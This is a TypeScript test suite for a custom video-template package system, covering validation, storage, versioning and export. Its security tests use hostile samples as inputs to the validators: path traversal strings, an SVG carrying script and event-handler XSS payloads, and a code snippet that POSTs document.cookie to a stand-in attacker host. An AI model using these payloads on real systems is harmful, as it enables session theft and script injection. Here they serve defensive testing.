import { describe, it, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import JSZip from 'jszip';
import type { DeviceKind, DeviceTransform, MockupProject } from '../types/mockup';
import { createInitialVideoState } from './videoStoryboard';
import {
  buildSampleCustomTemplateArtifact,
  SAMPLE_CUSTOM_TEMPLATES,
} from './sampleCustomTemplates';
import {
  checkSemverCompatibility,
  computeSourceFilesDigest,
  isSafePackagePath,
  parseAndValidateMstpPackage,
  sanitizeSvgMarkup,
  scanAdvancedSourceCode,
} from './templatePackageValidator';
import {
  buildUniversalTemplateAssetBindings,
  evaluateTemplateAssetRequirements,
} from './templateAssetBindings';
import {
  __resetInMemoryCustomTemplatesForTests,
  deleteCustomTemplate,
  duplicateCustomTemplate,
  getCustomTemplate,
  getCustomTemplateAssets,
  installCustomTemplatePackage,
  listCustomTemplates,
  renameCustomTemplate,
  restoreCustomTemplateVersion,
  saveCustomTemplateCustomization,
  toggleFavoriteCustomTemplate,
  updateCustomTemplate,
} from './customTemplateStorage';
import {
  exportBuiltInTemplateAsMstp,
  exportCustomTemplatePackage,
} from './templateExporter';
import {
  AI_CREATOR_KIT_FILES,
  buildAiTemplateCreationPrompt,
  generateAiTemplateCreatorKitZip,
} from './aiTemplateCreatorKit';
import {
  applyCustomTemplateToVideoState,
  buildActiveCustomTemplateRuntimePayload,
  buildScenesForCustomTemplate,
  resolveTemplateTextTokens,
} from './customTemplateRuntime';
import {
  getApprovedAdvancedTemplateIds,
  isAdvancedTemplateRegistered,
} from '../remotion/customRegistry';
import { serializeVideoStoryboardMap } from './firestoreSerializer';

function makeDeviceTransform(id: DeviceKind): DeviceTransform {
  return {
    id,
    visible: true,
    x: 0,
    y: 0,
    scale: 1,
    rotation: 0,
    opacity: 1,
    shadowIntensity: 0.5,
    zIndex: 1,
    finish: 'space-black',
    fitMode: 'cover',
    cropOffsetX: 0,
    cropOffsetY: 0,
    cropZoom: 1,
  };
}

function createMockProject(options?: {
  includeTablet?: boolean;
  includeMobile?: boolean;
  includeFullPage?: boolean;
}): MockupProject {
  const dummyPng =
    'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
  const includeTablet = options?.includeTablet ?? true;
  const includeMobile = options?.includeMobile ?? true;
  const includeFullPage = options?.includeFullPage ?? true;

  const screenshots: MockupProject['screenshots'] = {
    desktop: {
      device: 'desktop',
      source: 'captured',
      dataUrl: dummyPng,
      width: 1440,
      height: 900,
      capturedAt: 1700000000000,
      captureMode: 'viewport',
    },
    laptop: {
      device: 'laptop',
      source: 'captured',
      dataUrl: dummyPng,
      width: 1280,
      height: 800,
      capturedAt: 1700000000001,
      captureMode: 'viewport',
    },
    ...(includeTablet
      ? {
          tablet: {
            device: 'tablet' as const,
            source: 'captured' as const,
            dataUrl: dummyPng,
            width: 820,
            height: 1180,
            capturedAt: 1700000000002,
            captureMode: 'viewport' as const,
          },
        }
      : {}),
    ...(includeMobile
      ? {
          smartphone: {
            device: 'smartphone' as const,
            source: 'captured' as const,
            dataUrl: dummyPng,
            width: 390,
            height: 844,
            capturedAt: 1700000000003,
            captureMode: 'viewport' as const,
          },
        }
      : {}),
  };

  return {
    id: 'proj-test-001',
    name: 'Acme Studio',
    websiteUrl: 'https://acme-studio.example.com',
    templateId: 'hero-showcase',
    createdAt: 1700000000000,
    updatedAt: 1700000010000,
    screenshots,
    viewportScreenshots: screenshots,
    fullPageScreenshots: includeFullPage
      ? {
          desktop: {
            device: 'desktop',
            source: 'captured',
            dataUrl: dummyPng,
            width: 1440,
            height: 3600,
            capturedAt: 1700000000004,
            captureMode: 'fullPageAutoSplit',
            isFullPage: true,
            segments: [
              {
                partNumber: 1,
                totalParts: 2,
                dataUrl: dummyPng,
                width: 1440,
                height: 1800,
                offsetY: 0,
              },
              {
                partNumber: 2,
                totalParts: 2,
                dataUrl: dummyPng,
                width: 1440,
                height: 1800,
                offsetY: 1800,
              },
            ],
          },
        }
      : {},
    devices: {
      desktop: makeDeviceTransform('desktop'),
      laptop: makeDeviceTransform('laptop'),
      tablet: makeDeviceTransform('tablet'),
      smartphone: makeDeviceTransform('smartphone'),
    },
    background: {
      presetId: 'studio-dark',
      type: 'linear-gradient',
      color: '#0B0B0F',
      gradientFrom: '#0B0B0F',
      gradientTo: '#181826',
      gradientAngle: 135,
      opacity: 1,
      shadowIntensity: 0.6,
      canvasPadding: 64,
    },
    captureSettings: {
      viewports: {
        desktop: { width: 1440, height: 900 },
        laptop: { width: 1280, height: 800 },
        tablet: { width: 820, height: 1180 },
        smartphone: { width: 390, height: 844 },
      },
      delayMs: 800,
      fullPage: true,
      captureMode: 'fullPageAutoSplit',
    },
    exportSettings: {
      format: 'png',
      presetId: '1080p',
      width: 1920,
      height: 1080,
      aspectRatio: '16:9',
      transparent: false,
      quality: 0.95,
    },
  };
}

function artifactToBlob(artifact: { data: string | Uint8Array; mimeType: string }): Blob {
  if (typeof artifact.data === 'string') {
    return new Blob([artifact.data], { type: artifact.mimeType });
  }
  return new Blob([artifact.data.slice().buffer], { type: artifact.mimeType });
}

describe('Custom Remotion Template System (MSTP v1.0.0)', () => {
  beforeEach(() => {
    __resetInMemoryCustomTemplatesForTests();
  });

  describe('1. Reference Custom Templates (Type A JSON, Type A ZIP, Type B ZIP)', () => {
    it('validates all 3 reference custom templates end-to-end', async () => {
      assert.equal(SAMPLE_CUSTOM_TEMPLATES.length, 3);

      for (const sample of SAMPLE_CUSTOM_TEMPLATES) {
        const artifact = await buildSampleCustomTemplateArtifact(sample.id);
        const report = await parseAndValidateMstpPackage(
          artifactToBlob(artifact),
          artifact.fileName
        );

        assert.equal(
          report.ok,
          true,
          `Sample ${sample.id} should validate cleanly, errors: ${report.errors
            .map((e) => `${e.code}: ${e.message}`)
            .join('; ')}`
        );
        assert.ok(report.parsed, `Parsed package should exist for ${sample.id}`);
        assert.notEqual(report.compatibility.status, 'incompatible');
        assert.equal(
          report.securityFindings.filter((f) => f.severity === 'error').length,
          0
        );

        if (sample.id === 'cinematic-website-construction') {
          assert.equal(report.parsed.manifest.templateType, 'declarative');
          assert.ok(
            report.parsed.assets.length >= 1,
            'Construction ZIP should include sanitized SVG asset'
          );
          assert.equal(report.parsed.assets[0].mimeType, 'image/svg+xml');
        }

        if (sample.id === 'advanced-architectural-motion') {
          assert.equal(report.parsed.manifest.templateType, 'advanced-remotion');
          assert.ok(
            report.parsed.sourceFiles.length >= 1,
            'Type B ZIP should contain src/Composition.tsx'
          );
          assert.equal(isAdvancedTemplateRegistered(report.parsed.manifest.templateId), true);
          assert.ok(
            getApprovedAdvancedTemplateIds().includes(report.parsed.manifest.templateId)
          );
        }
      }
    });
  });

  describe('2. Security, Path Safety, SVG Sanitization & Schema Validation', () => {
    it('blocks path traversal and disallowed paths', () => {
      assert.equal(isSafePackagePath('manifest.json'), true);
      assert.equal(isSafePackagePath('assets/reticle.svg'), true);
      assert.equal(isSafePackagePath('../evil.json'), false);
      assert.equal(isSafePackagePath('/etc/passwd'), false);
      assert.equal(isSafePackagePath('assets/../../secret.txt'), false);
      assert.equal(isSafePackagePath('foo\\..\\bar.json'), false);
    });

    it('sanitizes malicious SVG markup and strips scripts, handlers, foreignObject, and external refs', () => {
      const maliciousSvg = `
        <svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)" viewBox="0 0 100 100">
          <script>window.pwned = true;</script>
          <foreignObject><body><iframe src="https://evil.test"></iframe></body></foreignObject>
          <a href="javascript:alert(2)"><rect width="100" height="100" onclick="steal()" /></a>
          <image href="https://evil.test/tracker.png" width="10" height="10" />
          <circle cx="50" cy="50" r="30" stroke="#3B82F6" fill="none" />
        </svg>
      `;
      const { sanitized, modified, removedReasons } = sanitizeSvgMarkup(maliciousSvg);
      assert.equal(modified, true);
      assert.ok(removedReasons.length >= 3);
      assert.equal(sanitized.toLowerCase().includes('<script'), false);
      assert.equal(sanitized.toLowerCase().includes('onload='), false);
      assert.equal(sanitized.toLowerCase().includes('onclick='), false);
      assert.equal(sanitized.toLowerCase().includes('javascript:'), false);
      assert.equal(sanitized.toLowerCase().includes('foreignobject'), false);
      assert.equal(sanitized.toLowerCase().includes('https://evil.test'), false);
      assert.equal(sanitized.includes('<circle'), true);
    });

    it('checks semver ranges accurately against installed Remotion version', () => {
      assert.equal(checkSemverCompatibility('^4.0.0', '4.0.547'), true);
      assert.equal(checkSemverCompatibility('>=4.0.0 <5.0.0', '4.0.547'), true);
      assert.equal(checkSemverCompatibility('^3.0.0', '4.0.547'), false);
      assert.equal(checkSemverCompatibility('>=5.0.0', '4.0.547'), false);
    });

    it('flags dangerous code patterns and disallowed imports in Type B TSX source', () => {
      const dangerousCode = `
        import axios from 'axios';
        export const BadComp = () => {
          const token = localStorage.getItem('secret');
          eval('1+1');
          fetch('https://attacker.invalid', { method: 'POST', body: document.cookie });
          return <div dangerouslySetInnerHTML={{ __html: token || '' }} />;
        };
      `;
      const findings = scanAdvancedSourceCode('src/Composition.tsx', dangerousCode);
      const errors = findings.filter((f) => f.severity === 'error');
      assert.ok(errors.length >= 5, `Expected >= 5 critical error findings, got ${errors.length}`);
      const codes = new Set(errors.map((f) => f.code));
      assert.equal(codes.has('DISALLOWED_SOURCE_IMPORT'), true);
      assert.equal(codes.has('FORBIDDEN_EVAL'), true);
      assert.equal(codes.has('FORBIDDEN_STORAGE_ACCESS'), true);
      assert.equal(codes.has('FORBIDDEN_NETWORK_API'), true);
      assert.equal(codes.has('FORBIDDEN_RAW_HTML'), true);
    });

    it('rejects malformed JSON, missing manifest, path traversal, executable files, disallowed deps, and remote URLs', async () => {
      // 1. Invalid JSON
      const badJsonRes = await parseAndValidateMstpPackage(
        new Blob(['{ not valid json'], { type: 'application/json' }),
        'broken.mstp.json'
      );
      assert.equal(badJsonRes.ok, false);

      // 2. ZIP missing manifest.json
      const emptyZip = new JSZip();
      emptyZip.file('README.md', 'hello');
      const noManifestBytes = await emptyZip.generateAsync({ type: 'uint8array' });
      const noManifestRes = await parseAndValidateMstpPackage(
        new Blob([noManifestBytes.slice().buffer], { type: 'application/zip' }),
        'no-manifest.zip'
      );
      assert.equal(noManifestRes.ok, false);
      assert.ok(noManifestRes.errors.some((e) => e.code === 'MISSING_MANIFEST'));

      // 3. ZIP with path traversal & executable .js file
      const evilZip = new JSZip();
      evilZip.file('../escape.json', '{}');
      evilZip.file('payload.js', 'alert(1)');
      const evilBytes = await evilZip.generateAsync({ type: 'uint8array' });
      const evilRes = await parseAndValidateMstpPackage(
        new Blob([evilBytes.slice().buffer], { type: 'application/zip' }),
        'evil.zip'
      );
      assert.equal(evilRes.ok, false);
      assert.ok(
        evilRes.errors.some(
          (e) => e.code === 'PATH_TRAVERSAL' || e.code === 'DISALLOWED_FILE_TYPE'
        )
      );

      // 4. Declarative JSON with unsupported schemaVersion, incompatible Remotion range, disallowed dep, bad component, and remote URL
      const invalidPkg = {
        manifest: {
          schemaVersion: '9.9.9',
          templateId: 'bad-template-1',
          name: 'Bad Template',
          version: '1.0.0',
          author: 'Test',
          description: 'Invalid test package',
          category: 'editorial',
          templateType: 'declarative',
          compatibleAppVersions: '>=2.0.0',
          compatibleRemotionVersions: '^2.0.0',
          requiredAssets: ['desktopScreenshot'],
          dependencies: ['axios'],
          compositionEntry: 'WebsitePresentationComposition',
          supportedAspectRatios: ['16:9'],
          defaultDurationSec: 20,
          defaultResolution: '1080p',
          defaultFps: 30,
          customizableProperties: [],
        },
        template: {
          schemaVersion: '1.0.0',
          templateId: 'bad-template-1',
          creativeDirection: {
            conceptName: 'Bad',
            visualTone: 'Bad',
            pacingProfile: 'Bad',
            recommendedIndustry: 'Test',
            animationStyleLabel: 'Bad',
          },
          theme: {
            baseStylePreset: 'minimal-editorial',
            isLightTheme: false,
            bgBase: 'https://evil.test/bg.png',
            bgSecondary: '#111111',
            surfaceColor: '#181818',
            borderColor: '#333333',
            textPrimary: '#ffffff',
            textMuted: '#aaaaaa',
            accentColor: '#3B82F6',
            showBlueprintGrid: false,
            showEditorialRules: false,
            showRadialGlow: false,
            frameStyle: 'floating',
            frameRadiusPx: 16,
            editorialSerif: false,
            headlineTransform: 'none',
            chapterNumbers: false,
          },
          deviceLayout: {
            primaryDevice: 'desktop',
            featuredDevices: ['desktop'],
            showDeviceFrames: true,
            showViewportLabels: true,
          },
          exportDefaults: {
            resolution: '1080p',
            fps: 30,
            bitrateMbps: 12,
          },
        },
        storyboard: {
          schemaVersion: '1.0.0',
          templateId: 'bad-template-1',
          totalDurationSec: 5,
          scenes: [
            {
              id: 's1',
              sceneNumber: 1,
              name: 'Bad Scene',
              component: 'NonExistentMotionWidget',
              durationSec: 5,
              overlayTitle: 'Test',
              overlaySubtitle: 'Sub',
              cameraMovement: 'dolly-in',
              transition: 'cross-dissolve',
              easing: 'expo-out',
              backgroundStyle: 'dark-studio',
              sfxCue: 'none',
              emphasisNote: 'Test',
            },
          ],
        },
      };
      const badPkgRes = await parseAndValidateMstpPackage(
        new Blob([JSON.stringify(invalidPkg)], { type: 'application/json' }),
        'invalid.mstp.json'
      );
      assert.equal(badPkgRes.ok, false);
      assert.equal(badPkgRes.compatibility.status, 'incompatible');
      assert.ok(badPkgRes.errors.length >= 3);
    });
  });

  describe('3. Universal Website Asset Bindings & Graceful Degradation', () => {
    it('maps captured screenshots and leaves missing optional devices strictly null (never fabricated)', async () => {
      const partialProject = createMockProject({
        includeTablet: false,
        includeMobile: false,
        includeFullPage: true,
      });
      const videoState = createInitialVideoState(null, partialProject.name, partialProject.websiteUrl);
      const bindings = buildUniversalTemplateAssetBindings(partialProject, videoState);

      assert.ok(bindings.desktopScreenshot?.primaryDataUrl);
      assert.ok(bindings.laptopScreenshot?.primaryDataUrl);
      assert.equal(bindings.tabletScreenshot, null);
      assert.equal(bindings.mobileScreenshot, null);
      assert.equal(bindings.screenshotSegments.desktop?.length, 2);
      assert.equal(bindings.websiteName, 'Acme Studio');
      assert.equal(bindings.projectMetadata.domain, 'acme-studio.example.com');

      const artifact = await buildSampleCustomTemplateArtifact('advanced-architectural-motion');
      const report = await parseAndValidateMstpPackage(artifactToBlob(artifact), artifact.fileName);
      assert.ok(report.parsed);

      const evalReport = evaluateTemplateAssetRequirements(report.parsed.manifest, bindings);
      assert.equal(evalReport.allRequiredSatisfied, true);
      assert.equal(evalReport.missingRequired.length, 0);
      assert.ok(evalReport.missingOptional.some((e) => e.key === 'tabletScreenshot'));
      assert.ok(evalReport.missingOptional.some((e) => e.key === 'mobileScreenshot'));
    });
  });

  describe('4. Custom Template Storage Lifecycle, Versioning & Runtime Resolution', () => {
    it('installs, customizes, updates with version history, restores prior version, duplicates, renames, favorites, and deletes', async () => {
      const artifact = await buildSampleCustomTemplateArtifact('premium-swiss-editorial');
      const report = await parseAndValidateMstpPackage(
        artifactToBlob(artifact),
        artifact.fileName
      );
      assert.equal(report.ok, true);
      assert.ok(report.parsed);

      const installed = await installCustomTemplatePackage(report.parsed, report.compatibility);
      assert.equal(installed.templateId, 'custom-swiss-editorial-pro');
      assert.equal(installed.manifest.version, '1.0.0');

      const list1 = await listCustomTemplates();
      assert.equal(list1.length, 1);

      // Favorite & Rename
      const fav = await toggleFavoriteCustomTemplate(installed.templateId);
      assert.ok(fav);
      assert.equal(fav.isFavorite, true);

      const renamed = await renameCustomTemplate(installed.templateId, 'Swiss Editorial Studio');
      assert.ok(renamed);
      assert.equal(renamed.manifest.name, 'Swiss Editorial Studio');

      // Customize
      const customized = await saveCustomTemplateCustomization(installed.templateId, {
        accentColorOverride: '#EF4444',
        customHeadlineOverride: 'Built for Modern Teams',
      });
      assert.ok(customized);
      assert.equal(customized.customization.accentColorOverride, '#EF4444');

      // Update to v1.1.0 -> should create version history snapshot of 1.0.0
      const updated = await updateCustomTemplate(
        installed.templateId,
        (prev) => ({
          ...prev,
          manifest: {
            ...prev.manifest,
            version: '1.1.0',
            name: 'Swiss Editorial Studio v1.1',
          },
        }),
        'Updated accent and typography'
      );
      assert.ok(updated);
      assert.equal(updated.manifest.version, '1.1.0');
      assert.equal(updated.versionHistory.length, 1);
      assert.equal(updated.versionHistory[0].version, '1.0.0');

      // Restore previous version
      const restored = await restoreCustomTemplateVersion(installed.templateId, 0);
      assert.ok(restored);
      assert.equal(restored.manifest.version, '1.0.0');
      assert.equal(restored.manifest.name, 'Swiss Editorial Studio');

      // Duplicate
      const copy = await duplicateCustomTemplate(installed.templateId);
      assert.ok(copy);
      assert.notEqual(copy.templateId, installed.templateId);
      assert.equal((await listCustomTemplates()).length, 2);

      // Runtime payload & videoState application
      const project = createMockProject();
      const baseVideo = createInitialVideoState(null, project.name, project.websiteUrl);
      const bindings = buildUniversalTemplateAssetBindings(project, baseVideo);
      const runtime = await buildActiveCustomTemplateRuntimePayload(restored);
      assert.equal(runtime.templateId, restored.templateId);
      assert.equal(runtime.theme.accentColor, '#EF4444');

      const appliedState = applyCustomTemplateToVideoState(baseVideo, restored, bindings);
      assert.equal(appliedState.activeCustomTemplateId, restored.templateId);
      assert.equal(appliedState.activeCustomTemplateName, restored.manifest.name);
      assert.ok(appliedState.scenes.length >= 3);

      // Token resolution check
      assert.equal(
        resolveTemplateTextTokens('Introducing {{websiteName}} on {{websiteUrl}}', bindings),
        'Introducing Acme Studio on acme-studio.example.com'
      );

      // Firestore serializer preserves custom template references cleanly within map key limits
      const serialized = serializeVideoStoryboardMap(appliedState);
      assert.ok(serialized);
      assert.equal(serialized.activeCustomTemplateId, restored.templateId);
      assert.equal(serialized.activeCustomTemplateName, restored.manifest.name);
      assert.ok(Object.keys(serialized).length <= 40);

      // Delete
      await deleteCustomTemplate(copy.templateId);
      await deleteCustomTemplate(installed.templateId);
      assert.equal((await listCustomTemplates()).length, 0);
      assert.equal(await getCustomTemplate(installed.templateId), null);
    });

    it('persists Type A ZIP binary SVG assets and computes Type B source SHA-256 digest', async () => {
      const zipArtifact = await buildSampleCustomTemplateArtifact('cinematic-website-construction');
      const reportZip = await parseAndValidateMstpPackage(
        artifactToBlob(zipArtifact),
        zipArtifact.fileName
      );
      assert.equal(reportZip.ok, true);
      assert.ok(reportZip.parsed);

      const installedZip = await installCustomTemplatePackage(
        reportZip.parsed,
        reportZip.compatibility
      );
      const storedAssets = await getCustomTemplateAssets(installedZip.templateId);
      assert.ok(storedAssets.length >= 1);
      assert.ok(storedAssets[0].dataUrl.startsWith('data:image/svg+xml'));

      const typeBArtifact = await buildSampleCustomTemplateArtifact('advanced-architectural-motion');
      const reportB = await parseAndValidateMstpPackage(
        artifactToBlob(typeBArtifact),
        typeBArtifact.fileName
      );
      assert.equal(reportB.ok, true);
      assert.ok(reportB.parsed);

      const digest = await computeSourceFilesDigest(reportB.parsed.sourceFiles);
      assert.ok(digest.length >= 16);

      const installedB = await installCustomTemplatePackage(
        reportB.parsed,
        reportB.compatibility,
        {
          developerApproval: {
            approved: true,
            approvedAt: Date.now(),
            approvedVersion: reportB.parsed.manifest.version,
            sourceDigest: digest,
            registeredInApp: true,
            reviewerNote: 'Verified in automated test',
          },
        }
      );
      const runtimeB = await buildActiveCustomTemplateRuntimePayload(installedB);
      assert.equal(runtimeB.templateType, 'advanced-remotion');
      assert.equal(runtimeB.approvedForExecution, true);
      assert.equal(runtimeB.registeredInApp, true);
    });
  });

  describe('5. Privacy-Safe Export & Round-Trip Re-Import', () => {
    it('exports a reusable package without client screenshots or credentials and re-imports cleanly', async () => {
      const artifact = await buildSampleCustomTemplateArtifact('cinematic-website-construction');
      const report = await parseAndValidateMstpPackage(
        artifactToBlob(artifact),
        artifact.fileName
      );
      assert.ok(report.parsed);
      const installed = await installCustomTemplatePackage(report.parsed, report.compatibility);

      const exported = await exportCustomTemplatePackage(installed, {
        format: 'zip',
        includeProjectAssets: false,
      });
      assert.equal(exported.includedProjectAssets, false);
      assert.ok(exported.fileName.endsWith('.mstp.zip'));

      // Inspect ZIP contents to verify zero client data / tokens
      const zip = await JSZip.loadAsync(await exported.blob.arrayBuffer());
      const manifestText = await zip.file('manifest.json')!.async('string');
      assert.equal(manifestText.includes('accessToken'), false);
      assert.equal(manifestText.includes('AIza'), false);
      assert.equal(manifestText.includes('data:image/png'), false);

      // Re-import round-trip
      const reimported = await parseAndValidateMstpPackage(exported.blob, exported.fileName);
      assert.equal(
        reimported.ok,
        true,
        `Round-trip re-import failed: ${reimported.errors.map((e) => e.message).join('; ')}`
      );
      assert.equal(reimported.parsed?.manifest.templateId, installed.templateId);
      assert.ok((reimported.parsed?.assets.length || 0) >= 1);
    });

    it('exports a built-in template as a valid re-importable MSTP package', async () => {
      const project = createMockProject();
      const videoState = createInitialVideoState(null, project.name, project.websiteUrl);
      const exported = await exportBuiltInTemplateAsMstp('minimal-editorial', {
        videoState,
        project,
        format: 'json',
        includeProjectAssets: false,
      });

      const reimported = await parseAndValidateMstpPackage(exported.blob, exported.fileName);
      assert.equal(
        reimported.ok,
        true,
        `Built-in export failed validation: ${reimported.errors.map((e) => e.message).join('; ')}`
      );
      assert.ok(reimported.parsed);
      assert.equal(reimported.parsed.manifest.templateType, 'declarative');
      assert.ok(reimported.parsed.storyboard.scenes.length >= 3);

      const installedBuiltIn = await installCustomTemplatePackage(
        reimported.parsed,
        reimported.compatibility
      );
      const bindings = buildUniversalTemplateAssetBindings(project, videoState);
      const scenes = buildScenesForCustomTemplate(installedBuiltIn, bindings);
      assert.ok(scenes.length >= 3);
    });
  });

  describe('6. AI Template Creator Kit Package & Prompt', () => {
    it('generates a complete AI Template Creator Kit ZIP with all 17 files and valid schemas', async () => {
      const { blob, fileName, fileList } = await generateAiTemplateCreatorKitZip();
      assert.ok(fileName.endsWith('.zip'));
      assert.equal(fileList.length, AI_CREATOR_KIT_FILES.length);

      const zip = await JSZip.loadAsync(await blob.arrayBuffer());
      for (const expectedPath of AI_CREATOR_KIT_FILES) {
        const entry = zip.file(expectedPath);
        assert.ok(entry, `Creator Kit ZIP missing ${expectedPath}`);
        const content = await entry.async('string');
        assert.ok(content.length > 20, `${expectedPath} should not be empty`);
        if (expectedPath.endsWith('.json')) {
          assert.doesNotThrow(() => JSON.parse(content), `${expectedPath} must be valid JSON`);
        }
      }

      const compatDoc = await zip.file('renderer-compatibility.md')!.async('string');
      assert.equal(compatDoc.includes('4.0.547'), true);

      // Verify example-template.json inside the kit validates cleanly as a real MSTP package
      const exampleJson = await zip.file('example-template.json')!.async('string');
      const exampleParsed = await parseAndValidateMstpPackage(
        new Blob([exampleJson], { type: 'application/json' }),
        'example-template.json'
      );
      assert.equal(
        exampleParsed.ok,
        true,
        `Kit example-template.json should validate: ${exampleParsed.errors
          .map((e) => `${e.code}: ${e.message}`)
          .join('; ')}`
      );

      const prompt = buildAiTemplateCreationPrompt();
      assert.equal(prompt.includes('MSTP'), true);
      assert.equal(prompt.includes('Universal Website Asset Bindings'), true);
      assert.equal(prompt.includes('4.0.547'), true);
    });
  });
});
